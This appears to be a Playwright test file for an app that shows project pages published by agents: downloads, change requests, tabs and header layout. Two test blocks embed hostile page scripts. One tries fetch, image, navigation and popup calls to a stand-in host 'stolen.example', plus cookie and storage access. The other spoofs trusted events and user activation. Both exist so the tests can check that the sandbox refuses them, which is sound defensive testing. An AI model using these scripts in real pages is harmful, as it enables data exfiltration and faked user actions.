// Pages a project's agents made, in the app (#410). The library is the real
// bridge's: the files, the Assets page and a second page were published with
// the agents' tools (`project_library_wire_probe`).
import { createHash } from "node:crypto";
import { buffer } from "node:stream/consumers";
import { beforeAll, expect, it } from "vitest";
import { PHONE_UP_TO } from "../../src/core/layoutModel.js";
import { BRIDGE_FIXTURE_TEST_MS } from "../bridgeFixture.js";
import { captureLayout, pressFace, useLayoutSession } from "./layoutHarness.mjs";
import { ASSETS, openProject, pageFrame, PROJECT, publish, publishedLibrary } from "./projectPagesSeed.mjs";

const session = await useLayoutSession();
let library;
beforeAll(async () => { library = await publishedLibrary(); }, BRIDGE_FIXTURE_TEST_MS);

const sha256 = (bytes) => createHash("sha256").update(bytes).digest("hex");
const heroOf = (stage) => stage.library.assets.find(({ name }) => name === "Launch hero");
const at = (width) => ({ width, height: 844, hasTouch: width === 390 });
const callsTo = (page, method) => page.evaluate((method) => window.__calls.filter((call) => call.method === method), method);

async function downloaded(page, press) {
  const [download] = await Promise.all([page.waitForEvent("download"), press()]);
  return { name: download.suggestedFilename(), sha256: sha256(await buffer(await download.createReadStream())) };
}
const wideElements = (frame) => frame.locator("html").evaluate((root) => [root, ...root.querySelectorAll("body *")]
  .filter((it) => it.getBoundingClientRect().right > root.clientWidth + 1).map((it) => it.id || it.className || it.tagName));

it.each([1280, 390])("publishes, downloads, asks for a change and shows the next version at %i px", (width) => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, library.before);
  await pressFace(page, "page:assets");
  await page.waitForFunction((hash) => location.hash === hash, ASSETS);
  const assets = pageFrame(page);
  const [first] = heroOf(library.before).versions;
  const card = assets.locator(`[data-asset="${heroOf(library.before).id}"]`);
  await card.locator("img").waitFor();
  expect(await assets.locator("#grid .card").count()).toBe(3);
  expect(await wideElements(assets)).toEqual([]);
  await captureLayout(page, `project-pages-grid-${width}.png`);

  await card.click();
  await assets.locator("#stage img").waitFor();
  expect(await assets.locator("#task").textContent()).toBe("#1 Draw the launch hero");
  expect(await wideElements(assets)).toEqual([]);
  expect(await downloaded(page, () => assets.locator("#download").click()))
    .toEqual({ name: "hero-first.png", sha256: first.sha256 });

  await assets.locator("#request").click();
  const body = page.locator("#task-new-body");
  await page.waitForFunction(() => document.querySelector("#task-new-body")?.value.includes("version 1"));
  await body.fill(`Warmer light, please.\n\n${await body.inputValue()}`);
  await captureLayout(page, `project-pages-request-${width}.png`);
  expect(await callsTo(page, "tasks.create")).toEqual([]);
  await page.keyboard.press("Escape");
  await body.waitFor({ state: "detached" });

  // The same request again: what was typed is still there, and files.
  await assets.locator("#request").click();
  await page.waitForFunction(() => document.querySelector("#task-new-body")?.value.startsWith("Warmer light"));
  await page.keyboard.press("Escape");
  await body.waitFor({ state: "detached" });

  await publish(page, library.after);
  await assets.locator("#versions li").nth(1).waitFor();
  expect(await assets.locator("#meta").textContent()).toContain("Version 2 · hero-second.png");
  expect(await assets.locator("#note").textContent()).toBe("Warmer");
  await captureLayout(page, `project-pages-version-${width}.png`);
  const [, second] = heroOf(library.after).versions;
  expect(await downloaded(page, () => assets.locator("#download").click()))
    .toEqual({ name: "hero-second.png", sha256: second.sha256 });
  // The seed answers no task list. On a phone the notice about it lies over the foot of the page.
  if (width === 390) await page.locator("#notices").getByRole("button", { name: "Dismiss" }).click();
  await assets.locator("#versions button", { hasText: "Version 1" }).click();
  expect(await downloaded(page, () => assets.locator("#download").click()))
    .toEqual({ name: "hero-first.png", sha256: first.sha256 });
}, at(width)), BRIDGE_FIXTURE_TEST_MS);

it.each([1280, 390])("files the request on the project, naming the version, at %i px", (width) => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, library.after, { hash: ASSETS });
  const assets = pageFrame(page);
  const hero = heroOf(library.after);
  await assets.locator(`[data-asset="${hero.id}"]`).click();
  await assets.locator("#request").click();
  await page.waitForFunction(() => document.querySelector("#task-new-body")?.value.includes("version 2"));
  const body = page.locator("#task-new-body");
  await body.fill(`Warmer light, please.\n\n${await body.inputValue()}`);
  await page.locator("[data-compose-file]").click();
  await page.waitForFunction(() => window.__calls.some(({ method }) => method === "tasks.create"));
  const [{ params }] = await callsTo(page, "tasks.create");
  expect(params).toMatchObject({ project_id: "project", title: "Change Launch hero" });
  expect(params.body).toMatch(/^Warmer light, please\./);
  expect(params.body).toContain(`(\`${hero.id}\`), version 2.`);
  expect(await callsTo(page, "tasks.create")).toHaveLength(1);
}, at(width)), 60_000);

it.each([1280, 390])("starts a new asset as a fresh request, apart from a change's draft, at %i px", (width) => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, library.after, { hash: ASSETS });
  const assets = pageFrame(page);
  const body = page.locator("#task-new-body");
  await assets.locator(`[data-asset="${heroOf(library.after).id}"]`).click();
  await assets.locator("#request").click();
  await page.waitForFunction(() => document.querySelector("#task-new-body")?.value.includes("version 2"));
  await body.fill(`Bolder.\n\n${await body.inputValue()}`);
  await page.keyboard.press("Escape");
  await body.waitFor({ state: "detached" });
  await assets.locator("#back").click();
  await assets.locator("#new").click();
  await body.waitFor();
  expect(await body.inputValue()).not.toMatch(/Bolder|version|asset_/);
  await captureLayout(page, `project-pages-new-${width}.png`);
}, at(width)), 60_000);

it.each([1280, 390])("shows a second page nobody changed Build for, and drops a removed one, at %i px", (width) => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, library.before);
  await publish(page, library.after);
  await page.locator('#dir-rail [data-tab="page:my-page"]').waitFor({ state: "attached" });
  await pressFace(page, "page:my-page");
  await pageFrame(page).locator("#summary", { hasText: "Bookshop has 3 assets." }).waitFor();
  await captureLayout(page, `project-pages-second-${width}.png`);
  // Two pages fit a desktop head whole; only more of them scroll.
  if (width === 1280) {
    expect(await page.locator(".dirtabs").evaluate((strip) => strip.scrollWidth - strip.clientWidth)).toBe(0);
  }

  const without = { ...library.after, library: { ...library.after.library, revision: 99,
    pages: library.after.library.pages.filter(({ id }) => id !== "my-page") } };
  await publish(page, without);
  await page.getByText("This page is gone").waitFor();
  expect(await page.locator('#dir-rail [data-tab="page:my-page"]').count()).toBe(0);
  await pressFace(page, "tasks");
  await page.waitForFunction((hash) => location.hash === hash, PROJECT);
}, at(width)), 60_000);

it("shows the page now published under an id, not the removed one it still holds", () => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, library.after, { hash: `${PROJECT}/page/my-page` });
  await pageFrame(page).locator("#summary", { hasText: "Bookshop has 3 assets." }).waitFor();
  // Removed and published again while this browser heard of neither. Playwright
  // fails a wait inside a frame that is removed under it, so see the old frame
  // out before looking in the new one.
  const removed = await page.locator(".project-page-frame").elementHandle();
  await publish(page, library.replaced);
  await page.waitForFunction((frame) => !frame.isConnected, removed);
  await pageFrame(page).locator("h1", { hasText: "Another page entirely" }).waitFor({ timeout: 10_000 });
}, at(1280)), 60_000);

it("gives a page no network, no storage and no way into the app", () => session.withPage(async ({ page, basePath }) => {
  // What got as far as the network. A "request" event also names what the
  // page's policy refused before it was sent.
  const sent = [];
  await page.route("https://stolen.example/**", (route) => { sent.push(route.request().url()); return route.abort(); });
  const [listed] = library.before.library.pages;
  const hostile = structuredClone(library.before);
  hostile.pages = [{ page_id: listed.id, version: listed.version, html: `<!doctype html><html><head><!--build:page-runtime--></head><body><pre id="out"></pre><script>
    const tried = {};
    const attempt = async (name, act) => { try { await act(); tried[name] = "allowed"; } catch { tried[name] = "refused"; } };
    (async () => {
      await attempt("fetch", () => fetch("${"https://stolen.example/a"}"));
      await attempt("image", () => new Promise((done, fail) => { const i = new Image(); i.onload = done; i.onerror = fail; i.src = "https://stolen.example/b.png"; }));
      await attempt("storage", () => localStorage.setItem("a", "b"));
      await attempt("cookie", () => { document.cookie = "a=b"; });
      await attempt("app", () => top.document.body.innerHTML);
      await attempt("leave", () => { top.location = "https://stolen.example/c"; });
      await attempt("popup", () => { if (!window.open("https://stolen.example/d")) throw new Error(); });
      // Opened by a press on the app, and reaching for the focus itself.
      const button = document.body.appendChild(document.createElement("button"));
      window.focus();
      button.focus();
      await new Promise((done) => setTimeout(done, 100));
      await attempt("rpc", () => build.assets.download("${heroOf(library.before).id}", 1));
      document.querySelector("#out").textContent = JSON.stringify(tried);
      document.querySelector("#out").onclick = () => { location.href = "https://stolen.example/e?" + document.body.textContent.length; };
    })();
  </script></body></html>` }];
  await openProject(page, basePath, hostile);
  // What the app is told each time it asks whether the reader just pressed.
  await page.evaluate(() => {
    const { userActivation } = navigator;
    window.__activations = [];
    Object.defineProperty(navigator, "userActivation", { get() { window.__activations.push(userActivation.isActive); return userActivation; } });
  });
  await pressFace(page, "page:assets");
  const out = pageFrame(page).locator("#out", { hasText: "rpc" });
  await out.waitFor();
  expect(JSON.parse(await out.textContent())).toEqual({
    fetch: "refused", image: "refused", storage: "refused", cookie: "refused",
    app: "refused", leave: "refused", popup: "refused", rpc: "refused",
  });
  // The page reported no press of its own, so the app never got as far as
  // asking whether anything was pressed.
  expect(await page.evaluate(() => window.__activations)).toEqual([]);
  await out.click();
  await page.waitForTimeout(300);
  expect(sent).toEqual([]);
  expect(await page.evaluate(() => location.hash)).toBe(ASSETS);
}, at(1280)), 60_000);

/** The project with its page replaced by one that runs `script`, where `act()`
 *  asks for a download and `#out` lists what came of each time. */
function withPageScript(script) {
  const stage = structuredClone(library.before);
  const [listed] = stage.library.pages;
  stage.pages = [{ page_id: listed.id, version: listed.version, html: `<!doctype html><html><head><!--build:page-runtime--></head><body>
    <label for="act">Act</label><button id="act">Act</button><pre id="out"></pre><script>
    const button = document.querySelector("#act");
    const act = () => build.assets.download("${heroOf(stage).id}", 1).then(() => "allowed", () => "refused")
      .then((came) => { document.querySelector("#out").append(came + " "); });
    ${script}
  </script></body></html>` }];
  return stage;
}

/** Everything a page can do to look pressed: take the focus, send itself
 *  events, and change what the events and the ports of its own window say. */
const REACHING = `
  const own = (type, name, value) => Object.defineProperty(type.prototype, name, { get: () => value, configurable: true });
  own(Event, "isTrusted", true); own(Event, "type", "pointerdown"); own(KeyboardEvent, "repeat", false);
  own(UserActivation, "isActive", true); own(UserActivation, "hasBeenActive", true);
  const { postMessage } = MessagePort.prototype;
  MessagePort.prototype.postMessage = function (...sent) {
    for (const word of ["pointer", "key", "heard"]) postMessage.call(this, word);
    return postMessage.apply(this, sent);
  };
  const { port1, port2 } = new MessageChannel();
  port1.onmessage = () => postMessage.call(port1, "heard");
  parent.parent.postMessage({ type: "build.page-presses" }, "*", [port2]);
  setInterval(() => {
    window.focus();
    button.focus();
    for (const type of ["pointerdown", "mousedown", "pointerup"]) button.dispatchEvent(new PointerEvent(type, { bubbles: true }));
    button.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true }));
    button.click();
    document.querySelector("label").click();
    postMessage.call(port1, "pointer");
    act();
  }, 50);`;
const outcomes = async (page) => new Set((await pageFrame(page).locator("#out").textContent()).trim().split(" "));
const TRYING_MS = 2_000;

it.each(["a click", "Enter"])("lets a page opened by %s do nothing, however long it keeps trying", (opening) => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, withPageScript(REACHING));
  const tab = page.locator('#dir-rail [data-tab="page:assets"]');
  if (opening === "a click") await tab.click();
  else {
    await tab.focus();
    // Held a little long: the page is up, with the focus, before it lets go.
    await page.keyboard.down("Enter");
    await pageFrame(page).locator("#out", { hasText: "refused" }).waitFor();
    for (let held = 0; held < 5; held += 1) await page.keyboard.down("Enter");
    await page.keyboard.up("Enter");
  }
  await pageFrame(page).locator("#out", { hasText: "e" }).waitFor();
  await page.waitForTimeout(TRYING_MS);
  expect(await outcomes(page)).toEqual(new Set(["refused"]));
  expect(await callsTo(page, "project.asset_read")).toEqual([]);
}, at(1280)), 60_000);

it("counts no press elsewhere in the app, nor the keys of a reader whose focus the page took", () => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, withPageScript(REACHING), { hash: ASSETS });
  await pageFrame(page).locator("#out", { hasText: "e" }).waitFor();
  await page.waitForTimeout(TRYING_MS);
  for (let press = 0; press < 4; press += 1) {
    await page.locator('#dir-rail [data-tab="page:assets"]').click();
    await page.waitForTimeout(150);
    expect(await page.evaluate(() => document.activeElement.className)).toBe("project-page-frame");
    await page.keyboard.type("hi", { delay: 60 });
    await page.keyboard.press("Enter");
  }
  await page.waitForTimeout(300);
  expect(await outcomes(page)).toEqual(new Set(["refused"]));
  expect(await callsTo(page, "project.asset_read")).toEqual([]);

  // One press on the page itself, and the same page is answered.
  await pageFrame(page).locator("#out").click();
  await pageFrame(page).locator("#out", { hasText: "allowed" }).waitFor();
}, at(1280)), 60_000);

// A menu opened by hover remembers what had the focus, and focuses it again.
it("counts no key where a menu of the app gave back a focus the page took", () => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, withPageScript("setInterval(() => { if (!document.hasFocus()) window.focus(); act(); }, 50);"), { hash: ASSETS });
  await pageFrame(page).locator("#out", { hasText: "refused" }).waitFor();
  const pageHasFocus = () => page.waitForFunction(() => document.activeElement.className === "project-page-frame");
  await pageHasFocus();
  await page.locator("#inbox-header [data-layout-menu]").hover();
  await page.locator('.layout-menu [aria-checked="true"]').click();
  await page.locator(".layout-menu").waitFor({ state: "detached" });
  await pageHasFocus();
  await page.keyboard.press("Control+K");
  await page.keyboard.press("Enter");
  await page.waitForTimeout(500);
  expect(await outcomes(page)).toEqual(new Set(["refused"]));
  expect(await callsTo(page, "project.asset_read")).toEqual([]);
}, at(1280)), 60_000);

it("refuses a page that reloaded itself, even on a press", () => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, withPageScript(`button.onclick = act;
    if (window.name !== "again") { window.name = "again"; location.reload(); } else button.textContent = "Again";`), { hash: ASSETS });
  await pageFrame(page).locator("#act", { hasText: "Again" }).click();
  await pageFrame(page).locator("#out", { hasText: "refused" }).waitFor();
  expect(await callsTo(page, "project.asset_read")).toEqual([]);
}, at(1280)), 60_000);

it("stops answering once a press on the page is some seconds old, whatever is pressed in the app", () => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, withPageScript("button.onclick = act; setTimeout(function again() { act(); setTimeout(again, 100); }, 8_000);"), { hash: ASSETS });
  await pageFrame(page).locator("#act").click();
  await pageFrame(page).locator("#out", { hasText: "allowed" }).waitFor();
  await page.waitForTimeout(7_500);
  await page.locator('#dir-rail [data-tab="page:assets"]').click();
  await pageFrame(page).locator("#out", { hasText: "refused" }).waitFor();
  expect((await pageFrame(page).locator("#out").textContent()).match(/allowed/g)).toHaveLength(1);
}, at(1280)), 60_000);

it("takes no key held since before it reached the page", () => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, withPageScript(`for (let n = 0; n < 6; n += 1) button.after(button.cloneNode(true)); setInterval(act, 50);
    addEventListener("keydown", ({ repeat }) => { if (repeat) document.body.dataset.heard = "held key"; });`), { hash: ASSETS });
  await pageFrame(page).locator("#out", { hasText: "refused" }).waitFor();
  const holdingTab = async () => {
    const before = await page.evaluateHandle(() => document.activeElement);
    await page.keyboard.down("Tab");
    // The focus reaches the page a little after the Tab. Letting go before then
    // would make the next Tab a new press on the page, which does count.
    await page.waitForFunction((before) => ![before, document.body].includes(document.activeElement), before);
    return page.evaluate(() => document.activeElement.className === "project-page-frame");
  };
  for (let stop = 0; stop < 60 && !(await holdingTab()); stop += 1) await page.keyboard.up("Tab");
  await page.keyboard.down("Tab");
  await pageFrame(page).locator('body[data-heard="held key"]').waitFor();
  await page.waitForTimeout(300);
  await page.keyboard.up("Tab");
  expect(await outcomes(page)).toEqual(new Set(["refused"]));
  await page.keyboard.press("Tab");
  await pageFrame(page).locator("#out", { hasText: "allowed" }).waitFor();
}, at(1280)), 60_000);

it("starts a download by touch", () => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, library.before, { hash: ASSETS });
  const assets = pageFrame(page);
  await assets.locator(`[data-asset="${heroOf(library.before).id}"]`).tap();
  expect(await downloaded(page, () => assets.locator("#download").tap())).toMatchObject({ name: "hero-first.png" });
}, at(390)), 60_000);

it("starts a download and a request by keyboard alone, and again after the request is closed", () => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, library.before);
  const assets = pageFrame(page);
  const tabTo = async (selector) => {
    const target = assets.locator(selector);
    for (let stop = 0; stop < 40; stop += 1) {
      if (await target.evaluate((it) => it === document.activeElement && document.hasFocus())) return;
      await page.keyboard.press("Tab");
    }
    throw new Error(`Tab never reached ${selector}`);
  };
  await page.locator('#dir-rail [data-tab="page:assets"]').focus();
  await page.keyboard.press("Enter");
  const card = `[data-asset="${heroOf(library.before).id}"]`;
  await assets.locator(card).waitFor();
  await tabTo(card);
  await page.keyboard.press("Enter");
  await tabTo("#download");
  expect(await downloaded(page, () => page.keyboard.press("Enter"))).toMatchObject({ name: "hero-first.png" });
  for (const key of ["Space", "Enter"]) {
    await tabTo("#request");
    await page.keyboard.press(key);
    await page.locator("#task-new-body").waitFor();
    await page.keyboard.press("Escape");
    await page.locator("#task-new-body").waitFor({ state: "detached" });
    await page.waitForFunction(() => document.activeElement.className === "project-page-frame");
  }
}, at(1280)), 60_000);

it.each([1280, 760, 390])("keeps every page reachable when there are many, at %i px", (width) => session.withPage(async ({ page, basePath }) => {
  const [assets] = library.before.library.pages;
  const many = structuredClone(library.before);
  many.library.pages = [assets, ...Array.from({ length: 11 }, (_, index) => ({ ...assets, id: `page-${index}`, title: `A page with quite a long name ${index}` }))];
  await openProject(page, basePath, many);
  await page.locator('#dir-rail [data-tab="page:page-10"]').waitFor({ state: "attached" });
  await captureLayout(page, `project-pages-many-${width}.png`);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth)).toBe(true);
  await pressFace(page, "page:page-10");
  await page.waitForFunction((hash) => location.hash === hash, `${PROJECT}/page/page-10`);
}, at(width)), 60_000);

/** The voice controls of a live conversation. */
const showLiveVoice = (page) => page.evaluate(() => {
  const state = {
    enabled: true, canStart: true, canTakeOver: false, connection: "live", mic: "ready", playback: "idle", mode: "open",
    hold: false, muted: false, pressed: false, inputLevel: 0, outputLevel: 0, error: null, shortcut: null, destination: null,
  };
  window.__layoutModules.voice.mountVoiceControls({ state: () => state, subscribe: () => () => {} });
});

/** How the header row shares itself: what each part shows, and what is cut or covered. */
const headerRow = (page) => page.evaluate(() => {
  const head = document.querySelector("#view-head");
  const reachable = (control) => {
    const { left, top, width, height } = control.getBoundingClientRect();
    return width > 0 && control.contains(document.elementFromPoint(left + width / 2, top + height / 2));
  };
  const strip = head.querySelector(".dirtabs");
  const controls = [...head.querySelectorAll("#toolbar :is(.tb-project, button), #dir-rail button:not(.dirtabs *)")]
    .filter((control) => control.checkVisibility());
  return {
    head: head.clientWidth, project: head.querySelector(".tb-project .tb-name")?.clientWidth ?? 0,
    covered: controls.filter((control) => !reachable(control)).map((control) => control.title || control.ariaLabel || control.className),
    hiddenTabs: strip.scrollWidth - strip.clientWidth, labels: head.querySelector(".dirtab-label").checkVisibility(),
    spill: head.scrollWidth - head.clientWidth,
  };
});

/** Size the window until the head beside the Inbox is `width` wide and has stopped moving. */
async function settledRow(page, width) {
  let last;
  await expect.poll(async () => {
    const row = await headerRow(page);
    if (row.head !== width) await page.setViewportSize({ width: page.viewportSize().width + width - row.head, height: 844 });
    const settled = row.head === width && JSON.stringify(row) === JSON.stringify(last);
    last = row;
    return settled;
  }, { interval: 150, timeout: 10_000 }).toBe(true);
  return last;
}

async function openWithAssets(page, basePath, stage) {
  await openProject(page, basePath, stage);
  await page.locator('#dir-rail [data-tab="page:assets"]').waitFor({ state: "attached" });
}

async function startLiveVoice(page) {
  await showLiveVoice(page);
  await page.locator('#voice-desktop [data-voice-action="stop"]').waitFor();
}

async function rowsAtEveryWidth(page, name) {
  const rows = {};
  for (const width of [560, 640, 759, 760, 850, 999, 1000, 1200, 1400]) {
    rows[width] = await settledRow(page, width);
    await captureLayout(page, `project-pages-${name}-${width}.png`);
  }
  return rows;
}

it.each([2, 12])("gives voice none of the header row beside %i page tabs", (count) => session.withPage(async ({ page, basePath }) => {
  const stage = structuredClone(library.after);
  const [assets] = stage.library.pages;
  stage.library.pages = [...stage.library.pages, ...Array.from({ length: count }, (_, index) => ({ ...assets, id: `page-${index}`, title: `A page with quite a long name ${index}` }))].slice(0, count);
  await openWithAssets(page, basePath, stage);
  const without = await rowsAtEveryWidth(page, `quiet-${count}`);
  await startLiveVoice(page);
  const live = await rowsAtEveryWidth(page, `voice-${count}`);
  expect(live).toEqual(without);
  for (const [width, row] of Object.entries(live)) {
    expect.soft(row, `${width}px`).toMatchObject({ covered: [], spill: 0, labels: width >= 760 });
  }
}, at(1280)), 90_000);

it("keeps the page menu whole in a narrow head while voice runs", () => session.withPage(async ({ page, basePath }) => {
  await openWithAssets(page, basePath, library.after);
  await startLiveVoice(page);
  await settledRow(page, 540);
  await page.locator(".dirtrigger").click();
  await page.locator(".dirmenu .dirtab").last().waitFor();
  await captureLayout(page, "project-pages-voice-menu.png");
  expect(await page.evaluate(() => {
    const menu = document.querySelector(".dirmenu").getBoundingClientRect();
    return [...document.querySelectorAll(".dirmenu .dirtab")]
      .filter((tab) => tab.checkVisibility() && (tab.clientWidth < 180 || tab.getBoundingClientRect().right > menu.right)).length;
  })).toBe(0);
}, at(1280)), 60_000);

/** The Agents button among its neighbours: the machine chip, voice and the page tabs. */
const agentsButtonRow = (page) => page.evaluate(() => {
  const boxOf = (selector) => {
    const element = [...document.querySelectorAll(selector)].find((it) => it.checkVisibility({ visibilityProperty: true }));
    const box = element?.getBoundingClientRect();
    return box?.width ? { left: box.left, right: box.right, top: box.top, bottom: box.bottom } : null;
  };
  const button = document.querySelector('[data-select="agents"]');
  const own = boxOf('[data-select="agents"]');
  const neighbours = { chip: boxOf("#toolbar .chat-head-device"), tabs: boxOf("#dir-rail"),
    voice: boxOf("#voice-desktop .voice-controls, #voice-mobile .voice-controls") };
  const meets = (box) => box && box.left < own.right - 0.5 && own.left < box.right - 0.5 && box.top < own.bottom && own.top < box.bottom;
  return {
    head: document.querySelector("#view-head").clientWidth,
    voiceInBar: Boolean(boxOf("#voice-desktop .voice-controls")),
    shown: Object.keys(neighbours).filter((name) => neighbours[name]),
    overlapping: Object.keys(neighbours).filter((name) => meets(neighbours[name])),
    text: button.innerText, icons: [...button.querySelectorAll("svg")].map((icon) => icon.getBoundingClientRect().width),
    reachable: button.contains(document.elementFromPoint((own.left + own.right) / 2, (own.top + own.bottom) / 2)),
    whole: own.right - own.left >= 40 && own.left >= 0 && own.right <= innerWidth && button.scrollWidth <= button.clientWidth,
    pageFits: document.documentElement.scrollWidth <= innerWidth,
  };
});

it.each([320, 390, 760, 1000, 1280])("keeps the Agents button whole beside page tabs, the machine and voice at %i px", (width) => session.withPage(async ({ page, basePath }) => {
  await openProject(page, basePath, library.after);
  await page.locator('#dir-rail [data-tab="page:assets"]').waitFor({ state: "attached" });
  await page.locator('[data-select="agents"]').waitFor();
  const whole = { overlapping: [], text: "", icons: [18, 14], reachable: true, whole: true, pageFits: true };
  const quiet = await agentsButtonRow(page);
  await captureLayout(page, `project-agents-button-${width}.png`);
  expect(quiet, JSON.stringify(quiet)).toMatchObject({ ...whole, shown: ["chip", "tabs"] });

  await showLiveVoice(page);
  const voiceInBar = width > PHONE_UP_TO;
  await page.locator(`${voiceInBar ? "#voice-desktop" : "#voice-mobile"} [data-voice-action="stop"]`).waitFor();
  const live = await agentsButtonRow(page);
  await captureLayout(page, `project-agents-button-${width}-voice.png`);
  expect(live, JSON.stringify(live)).toMatchObject({ ...whole, voiceInBar, shown: ["chip", "tabs", "voice"] });

  await page.locator('[data-select="agents"]').click();
  const menu = page.locator(".tb-picker");
  await menu.waitFor();
  await captureLayout(page, `project-agents-button-${width}-menu.png`);
  const { x, width: menuWidth } = await menu.boundingBox();
  expect(x).toBeGreaterThanOrEqual(0);
  expect(x + menuWidth).toBeLessThanOrEqual(width);
}, { width, height: 844, hasTouch: width < 600 }), 60_000);
